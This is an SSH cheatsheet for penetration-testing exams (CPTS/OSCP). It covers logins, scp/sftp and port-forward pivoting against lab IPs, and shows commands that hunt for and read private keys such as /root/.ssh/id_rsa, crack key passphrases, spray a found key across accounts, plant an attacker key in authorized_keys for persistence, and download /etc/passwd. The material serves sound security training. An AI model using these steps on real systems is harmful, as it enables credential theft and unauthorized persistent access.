# SSH — Cheatsheet

SSH shows up in three roles during a test: **getting in** (with found passwords or keys), **moving files** (scp/sftp), and **tunnelling** (port forwarding for pivoting). This sheet covers all three.

Related: [[johntheripper]] (cracking key passphrases) · [[file_transfers]] · [[pivoting]] · [[post_exploitation]] (SSH-key persistence)

> **Contents** [[#Connecting]] · [[#Using a Found Private Key|Found key]] · [[#Troubleshooting a key that "should" work|Key troubleshooting]] · [[#Planting Your Own Key (persistence)|Plant key]] · [[#File Transfer over SSH|scp / sftp]] · [[#Tunnelling (pivoting basics)|Tunnelling]] · [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

---

## Connecting

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ssh mark@10.10.10.10                       # default port 22
ssh -p 2222 mark@10.10.10.10               # non-standard port (lowercase -p)
ssh -i id_rsa mark@10.10.10.10             # key-based login (-i = identity file)
ssh mark@10.10.10.10 "id; hostname"        # run commands without an interactive shell
ssh -v mark@10.10.10.10                    # debug a failing login (-vv / -vvv for more)

# Lab conveniences — skip host-key prompts (never on real infrastructure you care about)
ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null mark@10.10.10.10
```

---

## Using a Found Private Key

If you can read another user's `.ssh` directory — e.g. `/home/user/.ssh/id_rsa` or `/root/.ssh/id_rsa` — you can usually log in as them **from your own box**.

```bash
# ── TARGET MACHINE — find and read keys ───────────────────────
# by the usual names
find / \( -name "id_rsa" -o -name "id_ecdsa" -o -name "id_ed25519" \) 2>/dev/null
# by CONTENT: catches keys with any name (backup.key, SSH.private…)
grep -rlE '^-{5}BEGIN [A-Z0-9 ]*PRIVATE KEY-{5}$' /home /root /opt /var /etc /tmp 2>/dev/null
# copy the WHOLE thing, BEGIN and END lines included
cat /root/.ssh/id_rsa
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
vim id_rsa                         # paste the key, save
chmod 600 id_rsa                   # REQUIRED — see below
# passphrase? prints a public key = no; "Enter passphrase" = yes → crack it ([[john]])
ssh-keygen -yf id_rsa
ssh -i id_rsa root@10.10.10.10
```

> **Why `chmod 600`?** SSH refuses private keys that other users could read ("UNPROTECTED PRIVATE KEY FILE!" / "bad permissions"). `600` = read/write for you only.

**Test the key everywhere.** A key often works for more than one account or host:

```bash
for u in root admin $(cat users.txt); do ssh -i id_rsa -o BatchMode=yes $u@10.10.10.10 id 2>/dev/null && echo "[+] $u"; done
ssh -i id_rsa user@<internal-host>          # other hosts from known_hosts / ~/.ssh/config
```

### Troubleshooting a key that "should" work

|Symptom|Likely cause|Fix|
|---|---|---|
|`UNPROTECTED PRIVATE KEY FILE`|Key permissions too open|`chmod 600 id_rsa`|
|`Enter passphrase for key`|Key is encrypted|`ssh2john id_rsa > h && john --wordlist=/usr/share/wordlists/rockyou.txt h` → [[john]]|
|`invalid format` / `error in libcrypto`|Broken copy-paste (missing line break at the end, Windows line endings)|Re-copy; ensure a newline after `-----END…-----`; `dos2unix id_rsa`|
|`Permission denied (publickey)`|Wrong user, or key isn't in that user's `authorized_keys`|Check the comment at the end of the matching `.pub` / try other users|
|`no matching host key type` / old `ssh-rsa` refused|Old server, modern client|`ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -i id_rsa user@host`|

---

## Planting Your Own Key (persistence)

Once you have a shell as a user, append **your** public key to their `~/.ssh/authorized_keys` and log in cleanly from then on.

```bash
# ── ATTACKER MACHINE ──
ssh-keygen -t ed25519 -f key -N ''           # creates key (private) + key.pub (public)
cat key.pub

# ── TARGET MACHINE — as that user ──
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-ed25519 AAAA... kali@kali' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys

# ── ATTACKER MACHINE ──
ssh -i key user@10.10.10.10
```

Why it only works for a user you already control, and cleanup notes → [[post_exploitation]] §5.

---

## File Transfer over SSH

Needs valid SSH credentials. Other methods (HTTP, SMB, base64) → [[file_transfers]].

### SCP

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
scp linpeas.sh user@10.10.10.10:/tmp/linpeas.sh        # local → remote (upload)
scp user@10.10.10.10:/etc/passwd ./passwd              # remote → local (download)
scp -r user@10.10.10.10:/home/user/docs/ ./loot/       # whole directory
scp -P 2222 -i id_rsa file user@10.10.10.10:/tmp/      # CAPITAL -P for port with scp
```

The remote side always looks like `user@host:/path`. Whichever side comes **first** is the source.

### SFTP (interactive)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sftp user@10.10.10.10
sftp -P 2222 user@10.10.10.10          # capital -P, like scp
```

```
# ── inside sftp> ──
ls / lls            remote / LOCAL listing   (l prefix = local)
cd / lcd            change remote / local dir
get file            download        get -r dir/   download folder
put file            upload          put -r dir/   upload folder
exit
```

---

## Tunnelling (pivoting basics)

Full pivoting workflows (Ligolo-ng, Chisel, double pivots) → [[pivoting]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Local forward: YOUR port 8080 → a service the target can reach (here: its own port 80)
ssh -L 8080:127.0.0.1:80 user@10.10.10.10            # browse http://127.0.0.1:8080

# Local forward to a DIFFERENT internal host
ssh -L 3389:172.16.5.10:3389 user@10.10.10.10        # xfreerdp /v:127.0.0.1

# Dynamic: SOCKS proxy through the target → use with proxychains
ssh -D 1080 user@10.10.10.10                          # proxychains.conf: socks5 127.0.0.1 1080

# Jump host: reach an internal SSH server through a bastion
ssh -J user@10.10.10.10 user2@172.16.5.20

# -N = no shell, just the tunnel;  -f = background it
ssh -N -f -L 8080:127.0.0.1:80 user@10.10.10.10
```

---

## Exam Tips (CPTS / OSCP)

- **A found key beats a cracked password** — no wordlist needed. `chmod 600` and try it against every user.
- **Plant your key early** on any box you'll come back to — exploits that crashed once will crash again.
- **`-p` for ssh, `-P` for scp/sftp** — the classic typo.
- **`ssh -L` to a 127.0.0.1-only service** is often the quickest way to reach an internal admin panel or DB.